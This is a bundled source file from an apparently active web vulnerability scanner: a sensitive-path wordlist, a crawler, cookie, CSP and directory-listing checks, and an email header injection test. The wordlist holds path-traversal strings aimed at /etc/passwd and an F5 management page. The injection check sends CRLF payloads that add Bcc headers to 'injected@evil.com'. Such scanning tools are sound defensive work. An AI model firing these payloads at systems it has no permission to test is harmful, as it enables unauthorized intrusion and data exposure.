  "swagger/v1/swagger.json",
  "swagger/v1/swagger.json/",
  "swagger/v1/swagger.yaml",
  "swagger/v2/swagger.json",
  "swagger/v2/swagger.yaml",
  "swarm",
  "system/alert",
  "system/console",
  "system/console/bundles",
  "system/console/configMgr",
  "system/console/status-Bundlelist.txt",
  "system/df",
  "system/function/",
  "system/functions",
  "system/info",
  "system/namespaces",
  "system/providers",
  "system/secrets",
  "system/sling/cqform/defaultlogin.html",
  "tags/index",
  "tasks",
  "teamcity/app/rest/debug/database/tables",
  "teamcity/app/rest/debug/jvm",
  "teamcity/app/rest/debug/processes",
  "teamcity/app/rest/debug/threads",
  "teamcity/app/rest/debug/values/internal/environmentVariables",
  "teamcity/app/rest/debug/values/internal/properties",
  "teamcity/app/rest/server/licensingData",
  "teamcity/app/rest/server/plugins",
  "teamcity/guestAuth/app/rest/agents",
  "teamcity/guestAuth/app/rest/builds",
  "teamcity/guestAuth/app/rest/projects",
  "teamcity/guestAuth/app/rest/server",
  "teamcity/guestAuth/app/rest/users",
  "tekton-dashboard/",
  "Telerik.Web.UI.DialogHandler.aspx",
  "Telerik.Web.UI.WebResource.axd?type=rau",
  "telescope",
  "telescope/requests",
  "tempo/api/search",
  "tempo/api/traces/",
  "tempo/config",
  "tempo/status",
  "temporal/api/v1/namespaces",
  "temporal/api/v1/namespaces/default/workflows",
  "terraform.auto.tfvars",
  "terraform.tfstate",
  "terraform.tfstate.backup",
  "terraform.tfvars",
  "terragrunt.hcl",
  "test/pathtraversal/master/..%252f..%252f..%252f..%252f../etc/passwd",
  "thanos/api/v1/stores",
  "tmui/login.jsp",
  "tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp",
  "tmui/tmui/login/welcome.jsp",
  "topics",
  "trace",
  "tyk/apis",
  "tyk/keys",
  "tyk/policies",
  "ui/vault/",
  "umami/api/auth/login",
  "umami/api/websites",
  "umbraco",
  "unleash/api/admin/features",
  "unleash/api/admin/state/export",
  "unleash/api/client/features",
  "upstreams",
  "user/login",
  "user/sign_up",
  "users/index",
  "v1.0/actors",
  "v1.0/bindings",
  "v1.0/configuration",
  "v1.0/invoke",
  "v1.0/metadata",
  "v1.0/publish",
  "v1.0/secrets",
  "v1.0/state",
  "v1.40/configs",
  "v1.40/containers/json",
  "v1.40/images/json",
  "v1.40/secrets",
  "v1.40/swarm",
  "v1/.well-known/live",
  "v1/.well-known/ready",
  "v1/account",
  "v1/account/sessions",
  "v1/acl/policies",
  "v1/acl/tokens",
  "v1/agent/checks",
  "v1/agent/members",
  "v1/agent/self",
  "v1/agent/services",
  "v1/allocations",
  "v1/altair",
  "v1/auth-methods",
  "v1/auth/token/lookup-self",
  "v1/catalog/datacenters",
  "v1/catalog/nodes",
  "v1/catalog/services",
  "v1/chat-messages",
  "v1/chat/completions",
  "v1/client",
  "v1/completion-messages",
  "v1/completions",
  "v1/connect/ca/roots",
  "v1/console/variables",
  "v1/databases",
  "v1/datasets",
  "v1/debuginfo",
  "v1/deployments",
  "v1/embeddings",
  "v1/endpoint",
  "v1/environment",
  "v1/explorer",
  "v1/functions",
  "v1/graphiql",
  "v1/graphql",
  "v1/health/cache",
  "v1/health/db",
  "v1/health/queue",
  "v1/health/service/",
  "v1/health/storage/local",
  "v1/health/version",
  "v1/identity",
  "v1/identity/entity/id",
  "v1/internal/ui/services",
  "v1/ipam",
  "v1/jobs",
  "v1/kv/",
  "v1/longhorn/nodes",
  "v1/longhorn/settings",
  "v1/longhorn/volumes",
  "v1/meta",
  "v1/metadata",
  "v1/models",
  "v1/nodes",
  "v1/objects",
  "v1/playground",
  "v1/policy",
  "v1/projects",
  "v1/query",
  "v1/schema",
  "v1/scopes",
  "v1/secret/data/",
  "v1/service",
  "v1/sessions",
  "v1/status/leader",
  "v1/status/peers",
  "v1/storage/buckets",
  "v1/subscriptions",
  "v1/sys/auth",
  "v1/sys/config/state/sanitized",
  "v1/sys/health",
  "v1/sys/host-info",
  "v1/sys/internal/counters/tokens",
  "v1/sys/internal/ui/mounts",
  "v1/sys/mounts",
  "v1/sys/policies/acl",
  "v1/sys/seal-status",
  "v1/sys/storage/raft/autopilot/state",
  "v1/system/gc",
  "v1/targets",
  "v1/teams",
  "v1/users",
  "v1/webapi/ping",
  "v1/webapi/sessions",
  "v1/webapi/sites",
  "v1/webapi/sites/local/events",
  "v1/webapi/sites/local/namespaces/default/nodes",
  "v1/webapi/users",
  "v1alpha1/config",
  "v2/",
  "v2/_catalog",
  "v2/graphql",
  "v2/health/live",
  "v2/health/ready",
  "v2/keys/registry",
  "v2/keys/registry/secrets",
  "v2/machines",
  "v2/models",
  "v2/repository/index",
  "v2/tags/list",
  "v3/api-docs",
  "v3/api-docs/swagger-config",
  "v3/auth/user/list",
  "v3/cluster/member/list",
  "v3/clusters",
  "v3/graphql",
  "v3/kv/range",
  "v3/maintenance/status",
  "v3/projects",
  "v3/settings",
  "v3/tokens",
  "v3/users",
  "Vagrantfile",
  "values-dev.yaml",
  "values-prod.yaml",
  "values-staging.yaml",
  "values.yaml",
  "vapor/ui",
  "variables.tf",
  "varnish-status",
  "vector/api/graphql",
  "vector/health",
  "vercel.json",
  "version",
  "vmalert/api/v1/alerts",
  "vmalert/api/v1/groups",
  "vmalert/api/v1/rules",
  "vmui",
  "vmui/",
  "volumes",
  "vpn/index.html",
  "web-console/Invoker",
  "web/database/backup",
  "web/database/list",
  "web/database/manager",
  "web/login",
  "web/session/authenticate",
  "web/session/get_session_info",
  "web/webclient/version_info",
  "webhook-test/",
  "webhook/",
  "weblate/api/components/",
  "weblate/api/projects/",
  "weblate/api/translations/",
  "weblate/api/users/",
  "wp-admin/admin-ajax.php",
  "wp-admin/install.php",
  "wp-admin/setup-config.php",
  "wp-config-sample.php",
  "wp-content/debug.log",
  "wp-content/plugins/",
  "wp-content/themes/",
  "wp-content/uploads/",
  "wp-includes/",
  "wp-json/",
  "wp-json/oembed/1.0/embed",
  "wp-json/wc/v3/orders",
  "wp-json/wc/v3/products",
  "wp-json/wc/v3/settings",
  "wp-json/wc/v3/system_status",
  "wp-json/wp/v2/pages",
  "wp-json/wp/v2/posts",
  "wp-json/wp/v2/users",
  "wp-json/wp/v2/users/1",
  "wp-login.php",
  "xmlrpc.php",
  "xmlrpc/2/common",
  "xmlrpc/2/object",
  "xxl-job-admin/",
  "xxl-job-admin/toLogin",
  "zabbix.php?action=authentication.edit",
  "zabbix.php?action=dashboard.view",
  "zabbix.php?action=host.view",
  "zabbix.php?action=problem.view",
  "zabbix.php?action=user.list",
  "zeppelin/api/configurations/all",
  "zeppelin/api/credential",
  "zeppelin/api/interpreter",
  "zeppelin/api/notebook",
  "zeppelin/api/version",
  "zipkin/api/v2/dependencies",
  "zipkin/api/v2/services",
  "zipkin/api/v2/spans",
  "zipkin/api/v2/traces"
];

// packages/backend/src/checks/content-discovery/sources.ts
function localPath(value, origin, base = origin) {
  const trimmed = value.trim();
  if (!trimmed || trimmed.includes("*") || trimmed.includes("$") || trimmed.startsWith("//")) {
    return void 0;
  }
  try {
    const url = new URL(trimmed, base);
    if (url.origin !== origin || url.username || url.password) return void 0;
    if (!url.pathname.startsWith("/") || url.pathname === "/") return void 0;
    if (url.search.length > 256 || [...url.searchParams].length > 10) return void 0;
    return url.pathname + url.search;
  } catch {
    return void 0;
  }
}
function htmlCandidates(html, basePath, origin, maxPaths) {
  const out = [];
  const seen = /* @__PURE__ */ new Set();
  const href = /<(?:a|script)\b[^>]*\b(?:href|src)\s*=\s*["']([^"']+)["']/gi;
  let match;
  const base = new URL(basePath, origin).href;
  while ((match = href.exec(html.slice(0, 262144))) !== null && out.length < maxPaths) {
    const value = match[1];
    if (!value || value.startsWith("#") || value.startsWith("?")) continue;
    const path = localPath(value.replace(/&amp;/g, "&"), origin, base);
    if (!path || seen.has(path)) continue;
    if (/\/(?:logout|signout|delete|remove|destroy|reset|unsubscribe)(?:\/|$)/i.test(path)) continue;
    if (/\.(?:pdf|zip|gz|png|jpe?g|gif|svg|woff2?|css|mp4|mp3)(?:\?|$)/i.test(path)) continue;
    seen.add(path);
    out.push({ path, source: "html" });
  }
  return out;
}
function javascriptCandidates(source, basePath, origin, maxPaths) {
  const out = [];
  const seen = /* @__PURE__ */ new Set();
  const literal = /["'`]((?:\/|https?:\/\/)[A-Za-z0-9_./?=&%+-]{3,200})["'`]/gi;
  const base = new URL(basePath, origin).href;
  let match;
  while ((match = literal.exec(source.slice(0, 524288))) !== null && out.length < maxPaths) {
    const path = localPath(match[1] ?? "", origin, base);
    if (!path || seen.has(path)) continue;
    if (/\/(?:logout|signout|delete|remove|destroy|reset|unsubscribe)(?:\/|\?|$)/i.test(path)) continue;
    if (/\.(?:png|jpe?g|gif|svg|woff2?|css|mp4|mp3)(?:\?|$)/i.test(path)) continue;
    seen.add(path);
    out.push({ path, source: "javascript" });
  }
  return out;
}
function discoveryCandidates(robots, sitemap, origin, maxPaths) {
  const out = [];
  const seen = /* @__PURE__ */ new Set();
  const add = (value, source) => {
    if (out.length >= maxPaths) return;
    const path = localPath(value, origin);
    if (!path || seen.has(path)) return;
    seen.add(path);
    out.push({ path, source });
  };
  for (const line of robots.slice(0, 65536).split(/\r?\n/)) {
    const match2 = /^\s*(?:Allow|Disallow)\s*:\s*([^#\s]+)/i.exec(line);
    if (match2?.[1]) add(match2[1], "robots.txt");
  }
  const loc = /<loc(?:\s[^>]*)?>\s*([^<]+?)\s*<\/loc>/gi;
  let match;
  const xml = sitemap.slice(0, 262144);
  while ((match = loc.exec(xml)) !== null && out.length < maxPaths) {
    if (match[1]) add(match[1].replace(/&amp;/g, "&"), "sitemap.xml");
  }
  return out;
}

// packages/backend/src/checks/content-discovery/index.ts
var ERROR_SIGNATURES = [
  { re: /SQL syntax|SQLSTATE|ORA-\d{5}|PostgreSQL.*ERROR|SQLite\/JDBC/i, what: "SQL error" },
  { re: /Traceback \(most recent call last\)/i, what: "Python traceback" },
  { re: /at java\.|at org\.|\.java:\d+\)/i, what: "Java stack trace" },
  { re: /System\.\w+Exception|at System\./i, what: ".NET exception" },
  { re: /Fatal error:|Warning: .*on line \d+|Stack trace:/i, what: "PHP error" },
  { re: /ActiveRecord::|NoMethodError|\.rb:\d+:in/i, what: "Ruby error" },
  { re: /goroutine \d+ \[|panic:/i, what: "Go panic" },
  { re: /Exception in thread|java\.lang\./i, what: "Java exception" }
];
function classify200(path, body) {
  const low = path.toLowerCase();
  if ((low.includes("info.php") || low.includes("phpinfo")) && /phpinfo\(\)|PHP Version|php\.ini|Zend Engine/i.test(body)) {
    return { severity: Severity.HIGH, note: "phpinfo() output exposed \u2014 leaks full PHP/env configuration." };
  }
  if (low.includes(".git") && /ref:\s|\[core\]|repositoryformatversion/i.test(body)) {
    return { severity: Severity.HIGH, note: "Exposed .git metadata \u2014 source code may be reconstructable." };
  }
  if ((low.includes(".env") || low.endsWith("env")) && /^[A-Z0-9_]+=|APP_KEY|DB_(HOST|PASSWORD|USERNAME)|SECRET/im.test(body)) {
    return { severity: Severity.CRITICAL, note: "Exposed .env \u2014 application secrets/credentials disclosed." };
  }
  if (/-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/.test(body)) {
    return { severity: Severity.CRITICAL, note: "Private key material exposed." };
  }
  if ((low.includes("backup") || low.endsWith(".bak") || low.includes(".sql") || low.includes("dump")) && body.length > 0) {
    return { severity: Severity.HIGH, note: "Backup/database artifact reachable \u2014 may expose data or credentials." };
  }
  if (low.includes("wp-config") && /DB_PASSWORD|DB_NAME|AUTH_KEY/i.test(body)) {
    return { severity: Severity.CRITICAL, note: "wp-config contents exposed \u2014 database credentials disclosed." };
  }
  if ((low.includes(".htpasswd") || low.includes(".git-credentials")) && body.length > 0) {
    return { severity: Severity.HIGH, note: "Credential file reachable." };
  }
  if (low.includes("admin") || low.includes("dashboard") || low.includes("phpmyadmin") || low.includes("adminer")) {
    return { severity: Severity.LOW, note: "Administrative interface reachable \u2014 review authentication." };
  }
  return { severity: Severity.LOW, note: "Review whether this resource should be publicly reachable." };
}
function limitForAggressivity(aggr) {
  switch (aggr) {
    case ScanAggressivity.LOW:
      return 60;
    case ScanAggressivity.MEDIUM:
      return 200;
    case ScanAggressivity.HIGH:
      return WORDLIST.length;
    default:
      return 60;
  }
}
var content_discovery_default = defineCheck(({ step }) => {
  step("baseline", async (state, context) => {
    const spec = context.target.request.toSpec();
    const base = context.target.request.getPath().replace(/\/[^/]*$/, "/");
    spec.setMethod("GET");
    spec.setPath(`${base}oai-nope-${Date.now().toString(36)}-zzz`);
    spec.setQuery("");
    let baselineStatus;
    let baselineLength;
    try {
      const { response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        baselineStatus = response.getCode();
        baselineLength = response.getBody()?.toText()?.length ?? 0;
      }
    } catch {
    }
    const target = context.target.request;
    const scheme = target.getTls() ? "https" : "http";
    const defaultPort = target.getTls() ? 443 : 80;
    const origin = `${scheme}://${target.getHost()}${target.getPort() === defaultPort ? "" : `:${target.getPort()}`}`;
    const fetchText = async (path) => {
      const sourceSpec = target.toSpec();
      sourceSpec.setMethod("GET");
      sourceSpec.setPath(path);
      sourceSpec.setQuery("");
      sourceSpec.setBody("");
      try {
        const { response } = await context.sdk.requests.send(sourceSpec);
        return response?.getCode() === 200 ? response.getBody()?.toText() ?? "" : "";
      } catch {
        return "";
      }
    };
    const robots = await fetchText("/robots.txt");
    const sitemap = await fetchText("/sitemap.xml");
    const limit = limitForAggressivity(context.config.aggressivity);
    const profile = context.config.profile;
    const crawlCap = profile === "bug-bounty" ? 250 : profile === "try-harder" ? 160 : profile === "aggressive" ? 100 : profile === "medium" ? 60 : 30;
    const declared = discoveryCandidates(robots, sitemap, origin, crawlCap);
    const seen = new Set(declared.map((item) => item.path));
    const candidates = [...declared];
    const maxDepth = profile === "bug-bounty" ? 5 : profile === "try-harder" ? 4 : context.config.aggressivity === ScanAggressivity.HIGH ? 3 : context.config.aggressivity === ScanAggressivity.MEDIUM ? 2 : 1;
    const startBody = context.target.response?.getBody()?.toText() ?? "";
    for (const item of htmlCandidates(startBody, target.getPath(), origin, crawlCap)) {
      if (!seen.has(item.path)) {
        seen.add(item.path);
        candidates.push({ ...item, depth: 1 });
      }
    }
    for (const word of WORDLIST.slice(0, limit)) {
      const path = `/${word.replace(/^\/+/, "")}`;
      if (/\/(?:logout|signout|delete|remove|destroy|reset|unsubscribe)(?:\/|$)/i.test(path)) continue;
      if (!seen.has(path)) {
        seen.add(path);
        candidates.push({ path, source: "wordlist" });
      }
    }
    return continueWith({
      nextStep: "probe",
      state: {
        candidates,
        index: 0,
        baselineStatus,
        baselineLength,
        origin,
        maxDepth,
        crawlCap
      }
    });
  });
  step("probe", async (state, context) => {
    if (state.index >= state.candidates.length) {
      return done({ state });
    }
    const candidate = state.candidates[state.index];
    if (candidate === void 0) return done({ state });
    const { path, source } = candidate;
    const nextState = { ...state, index: state.index + 1, candidates: [...state.candidates] };
    const spec = context.target.request.toSpec();
    spec.setMethod("GET");
    const url = new URL(path, state.origin);
    spec.setPath(url.pathname);
    spec.setQuery(url.search.slice(1));
    spec.setBody("");
    try {
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const status = response.getCode();
        const body = response.getBody()?.toText() ?? "";
        const bodyLen = body.length;
        if (status >= 300 && status < 400 && (candidate.depth ?? 0) < state.maxDepth) {
          const location = response.getHeader("Location")?.[0];
          const redirected = location && localPath(location, state.origin, url.href);
          if (redirected && !nextState.candidates.some((item) => item.path === redirected)) {
            nextState.candidates.splice(nextState.index, 0, {
              path: redirected,
              source,
              depth: (candidate.depth ?? 0) + 1
            });
          }
        }
        if (status === 200 && !(state.baselineStatus === 200 && state.baselineLength !== void 0 && Math.abs(bodyLen - state.baselineLength) < 32)) {
          const contentType = response.getHeader("Content-Type")?.[0]?.toLowerCase() ?? "";
          if (url.search && source !== "wordlist" && (contentType.includes("html") || contentType.includes("json") || contentType.includes("xml"))) {
            context.runtime.discovery.enqueue(request.getId());
          }
          if ((contentType.includes("html") || contentType.includes("xml") || contentType.includes("javascript") || /\.(?:js|mjs)(?:\?|$)/i.test(path)) && (candidate.depth ?? 0) < state.maxDepth) {
            const remaining = Math.max(0, state.crawlCap - nextState.candidates.filter((item) => item.source === "html" || item.source === "javascript" || item.source === "sitemap.xml").length);
            const known = new Set(nextState.candidates.map((item) => item.path));
            const fromBody = contentType.includes("html") ? [
              ...htmlCandidates(body, path, state.origin, remaining),
              ...javascriptCandidates(body, path, state.origin, remaining)
            ] : contentType.includes("xml") ? discoveryCandidates("", body, state.origin, remaining) : javascriptCandidates(body, path, state.origin, remaining);
            const discovered = fromBody.filter((item, index) => !known.has(item.path) && fromBody.findIndex((candidate2) => candidate2.path === item.path) === index).slice(0, remaining).map((item) => ({ ...item, depth: (candidate.depth ?? 0) + 1 }));
            nextState.candidates.splice(nextState.index, 0, ...discovered);
          }
          const { severity, note } = classify200(path, body);
          const reportedSeverity = severity === Severity.LOW && source !== "wordlist" ? Severity.INFO : severity;
          const sensitive = scanSensitiveBody(body, request.getId(), request.getHost()).map((finding) => ({
            ...finding,
            name: `${finding.name} at ${path}`
          }));
          return continueWith({
            nextStep: "probe",
            state: nextState,
            findings: [
              {
                name: `Content discovery: ${path} (HTTP 200)`,
                description: `The path \`${path}\` was listed in ${source} and returned HTTP 200 OK (body ${bodyLen} bytes), distinct from the not-found baseline (HTTP ${state.baselineStatus ?? "?"}). ${note} A listed path is not by itself a vulnerability.`,
                severity: reportedSeverity,
                correlation: { requestID: request.getId(), locations: [] }
              },
              ...sensitive
            ]
          });
        }
        if (status >= 500) {
          const sig = ERROR_SIGNATURES.find((s) => s.re.test(body));
          if (sig !== void 0) {
            return continueWith({
              nextStep: "probe",
              state: nextState,
              findings: [
                {
                  name: `Content discovery: ${path} triggers ${sig.what} (HTTP ${status})`,
                  description: `The path \`${path}\` returned HTTP ${status} and the response body exposes a **${sig.what}**. The source was ${source}. Review the exact response before classifying exploitability.`,
                  severity: Severity.MEDIUM,
                  correlation: { requestID: request.getId(), locations: [] }
                }
              ]
            });
          }
        }
      }
    } catch {
    }
    return continueWith({ nextStep: "probe", state: nextState });
  });
  return {
    metadata: {
      id: "content-discovery",
      name: "Content & Directory Discovery",
      description: "Recursively crawls same-origin HTML links, robots.txt and sitemap.xml within depth and path caps; probes a bounded wordlist and scans fetched bodies for sensitive signals",
      type: "active",
      tags: [Tags.ATTACK_SURFACE, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.CRITICAL, Severity.HIGH, Severity.MEDIUM, Severity.LOW, Severity.INFO],
      aggressivity: { minRequests: 61, maxRequests: "Infinity" }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      candidates: [],
      index: 0,
      baselineStatus: void 0,
      baselineLength: void 0,
      origin: "",
      maxDepth: 1,
      crawlCap: 40
    })
  };
});

// packages/backend/src/checks/cookie-httponly-flag/index.ts
var SESSION_NAMES = [
  "session",
  "sess",
  "sid",
  "auth",
  "token",
  "jsessionid",
  "phpsessid",
  "asp.net_sessionid",
  "aspsessionid",
  "connect.sid"
];
function cookieName(setCookie) {
  const firstPair = setCookie.split(";")[0] ?? "";
  const eqIdx = firstPair.indexOf("=");
  return eqIdx === -1 ? firstPair.trim() : firstPair.slice(0, eqIdx).trim();
}
function hasAttribute(setCookie, attr) {
  return setCookie.split(";").slice(1).some((part) => part.trim().toLowerCase() === attr.toLowerCase());
}
function isSessionLike(name) {
  const lower = name.toLowerCase();
  return SESSION_NAMES.some((candidate) => lower.includes(candidate));
}
var cookie_httponly_flag_default = defineCheck(({ step }) => {
  step("checkHttpOnly", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const setCookies = response.getHeader("set-cookie");
    if (setCookies === void 0 || setCookies.length === 0) {
      return done({ state });
    }
    const findings = [];
    for (const cookie of setCookies) {
      if (!hasAttribute(cookie, "HttpOnly")) {
        const name = cookieName(cookie);
        const sessionLike = isSessionLike(name);
        findings.push({
          name: `Cookie '${name}' missing HttpOnly flag`,
          description: `The cookie \`${name}\` is set without the \`HttpOnly\` attribute, so it is readable by client-side JavaScript. If the application is affected by XSS, an attacker can steal this cookie.${sessionLike ? " This cookie name looks session/authentication related, increasing the impact." : ""}

**Remediation:** Add the \`HttpOnly\` attribute to the \`Set-Cookie\` header.`,
          severity: sessionLike ? Severity.MEDIUM : Severity.LOW,
          correlation: { requestID: request.getId(), locations: [] }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "cookie-httponly-flag",
      name: "Cookie Without HttpOnly Flag",
      description: "Detects cookies lacking the HttpOnly attribute, making them accessible to JavaScript and stealable via XSS",
      type: "passive",
      tags: [Tags.COOKIES, Tags.HTTPONLY],
      severities: [Severity.MEDIUM, Severity.LOW],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/cookie-secure-flag/index.ts
function cookieName2(setCookie) {
  const firstPair = setCookie.split(";")[0] ?? "";
  const eqIdx = firstPair.indexOf("=");
  return eqIdx === -1 ? firstPair.trim() : firstPair.slice(0, eqIdx).trim();
}
function hasAttribute2(setCookie, attr) {
  return setCookie.split(";").slice(1).some((part) => part.trim().toLowerCase() === attr.toLowerCase());
}
var cookie_secure_flag_default = defineCheck(({ step }) => {
  step("checkSecureFlag", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const isHttps = new URL(request.getUrl()).protocol === "https:";
    if (!isHttps) {
      return done({ state });
    }
    const setCookies = response.getHeader("set-cookie");
    if (setCookies === void 0 || setCookies.length === 0) {
      return done({ state });
    }
    const findings = [];
    for (const cookie of setCookies) {
      if (!hasAttribute2(cookie, "Secure")) {
        const name = cookieName2(cookie);
        findings.push({
          name: `Cookie '${name}' missing Secure flag`,
          description: `The cookie \`${name}\` is set over HTTPS without the \`Secure\` attribute. It may therefore be transmitted over plaintext HTTP, exposing it to network interception.

**Remediation:** Add the \`Secure\` attribute to the \`Set-Cookie\` header.`,
          severity: Severity.MEDIUM,
          correlation: { requestID: request.getId(), locations: [] }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "cookie-secure-flag",
      name: "Cookie Without Secure Flag",
      description: "Detects cookies set over HTTPS that lack the Secure attribute, allowing transmission over plaintext HTTP",
      type: "passive",
      tags: [Tags.COOKIES, Tags.SECURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/csp-evaluation/index.ts
var csp_evaluation_default = defineCheck(({ step }) => {
  step("evaluateCsp", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const findings = [];
    const push = (name, description, severity) => {
      findings.push({
        name,
        description,
        severity,
        correlation: { requestID: request.getId(), locations: [] }
      });
    };
    const csp = response.getHeader("content-security-policy")?.[0];
    if (csp === void 0 || csp.trim() === "") {
      push(
        "Missing Content-Security-Policy",
        "The response does not include a `Content-Security-Policy` header. A well-configured CSP is a strong defense-in-depth mitigation against XSS and data injection attacks.",
        Severity.LOW
      );
      return done({ findings, state });
    }
    const cspLower = csp.toLowerCase();
    const directives = /* @__PURE__ */ new Map();
    for (const part of cspLower.split(";")) {
      const trimmed = part.trim();
      if (trimmed === "") continue;
      const spaceIdx = trimmed.indexOf(" ");
      const name = spaceIdx === -1 ? trimmed : trimmed.slice(0, spaceIdx);
      const value = spaceIdx === -1 ? "" : trimmed.slice(spaceIdx + 1);
      directives.set(name, value);
    }
    const scriptSrc = directives.get("script-src") ?? directives.get("default-src");
    const defaultSrc = directives.get("default-src");
    if (scriptSrc !== void 0 && scriptSrc.includes("'unsafe-inline'")) {
      push(
        "CSP allows 'unsafe-inline' scripts",
        `The CSP \`script-src\` (or fallback \`default-src\`) directive includes \`'unsafe-inline'\`, which permits inline scripts and largely defeats the XSS protection CSP is meant to provide.

**Policy:**
\`\`\`
${csp}
\`\`\``,
        Severity.MEDIUM
      );
    }
    if (scriptSrc !== void 0 && scriptSrc.includes("'unsafe-eval'")) {
      push(
        "CSP allows 'unsafe-eval'",
        `The CSP includes \`'unsafe-eval'\`, allowing \`eval()\` and similar string-to-code APIs that broaden the XSS attack surface.

**Policy:**
\`\`\`
${csp}
\`\`\``,
        Severity.MEDIUM
      );
    }
    const hasWildcard = (value) => {
      if (value === void 0) return false;
      return value.split(/\s+/).some((token) => token === "*" || token === "http:" || token === "https:");
    };
    if (hasWildcard(scriptSrc) || hasWildcard(defaultSrc)) {
      push(
        "CSP uses a wildcard source",
        `The CSP \`script-src\`/\`default-src\` directive uses a wildcard (\`*\`, \`http:\` or \`https:\`), allowing scripts from any origin and negating most of the policy's value.

**Policy:**
\`\`\`
${csp}
\`\`\``,
        Severity.MEDIUM
      );
    }
    if (!directives.has("object-src")) {
      push(
        "CSP missing object-src 'none'",
        "The CSP does not define `object-src 'none'`. Without it, legacy plugin content (`<object>`, `<embed>`) can be used to bypass script restrictions.",
        Severity.LOW
      );
    }
    if (!directives.has("frame-ancestors")) {
      push(
        "CSP missing frame-ancestors",
        "The CSP does not define a `frame-ancestors` directive, so the page may be framed by other origins (clickjacking) unless `X-Frame-Options` is set.",
        Severity.LOW
      );
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "csp-evaluation",
      name: "Content-Security-Policy Weaknesses",
      description: "Evaluates the Content-Security-Policy header for weaknesses such as unsafe-inline, unsafe-eval, wildcard sources, and missing object-src/frame-ancestors directives",
      type: "passive",
      tags: [Tags.CSP, Tags.SECURITY_HEADERS],
      severities: [Severity.MEDIUM, Severity.LOW],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/directory-listing/index.ts
var LISTING_SIGNATURES = [
  "Index of /",
  "<title>Directory listing for",
  "[To Parent Directory]"
];
var directory_listing_default = defineCheck(({ step }) => {
  step("checkListing", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    for (const signature of LISTING_SIGNATURES) {
      if (body.includes(signature)) {
        return done({
          findings: [
            {
              name: "Directory Listing Enabled",
              description: `The response exposes an automatic directory listing, revealing the names of files and subdirectories. This can disclose backups, source, or other sensitive files not meant to be enumerable.

**Signature detected:**
\`\`\`
${signature}
\`\`\`

**Remediation:** Disable automatic directory indexing on the web server.`,
              severity: Severity.MEDIUM,
              correlation: { requestID: request.getId(), locations: [] }
            }
          ],
          state
        });
      }
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "directory-listing",
      name: "Directory Listing Enabled",
      description: "Detects responses that expose automatic directory listings revealing file and directory names",
      type: "passive",
      tags: [Tags.DIRECTORY_LISTING, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/email-header-injection/index.ts
var EMAIL_PARAM_NAMES = [
  "email",
  "to",
  "from",
  "cc",
  "bcc",
  "replyto",
  "reply_to",
  "sender",
  "recipient",
  "mail"
];
var INJECTED_ADDR = "injected@evil.com";
var PAYLOADS = [
  `test@test.com%0d%0aBcc:${INJECTED_ADDR}`,
  `test@test.com\r
Bcc:${INJECTED_ADDR}`,
  `test@test.com%0aCc:${INJECTED_ADDR}`
];
var MAIL_ERROR_SIGNATURES = [
  "mail()",
  "sendmail",
  "SMTP",
  "Invalid header",
  "header injection"
];
var EMAIL_VALUE = /^[^@\s]+@[^@\s]+\.[^@\s]+$/;
function looksLikeEmailParam(param) {
  const name = param.name.toLowerCase();
  if (EMAIL_PARAM_NAMES.some((n) => name.includes(n))) return true;
  return EMAIL_VALUE.test(param.value);
}
var email_header_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context).filter(looksLikeEmailParam);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0
      }
    });
  });
  step("testParam", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    const advance = () => continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
    const originalBody = context.target.response?.getBody()?.toText() ?? "";
    for (const payload of PAYLOADS) {
      const { request, response } = await context.sdk.requests.send(
        currentParam.inject(payload)
      );
      const body = response?.getBody()?.toText();
      if (body === void 0) continue;
      const reflectedInjection = body.includes(INJECTED_ADDR) || /\b(Bcc|Cc):/.test(body);
      const newMailError = MAIL_ERROR_SIGNATURES.find(
        (sig) => body.includes(sig) && !originalBody.includes(sig)
      );
      if (reflectedInjection || newMailError !== void 0) {
        const evidence = reflectedInjection ? `The injected recipient header (\`${INJECTED_ADDR}\`) was reflected in the response, indicating the CRLF sequence was not stripped.` : `A mail-handling error signature (\`${newMailError}\`) appeared that was not present in the baseline response.`;
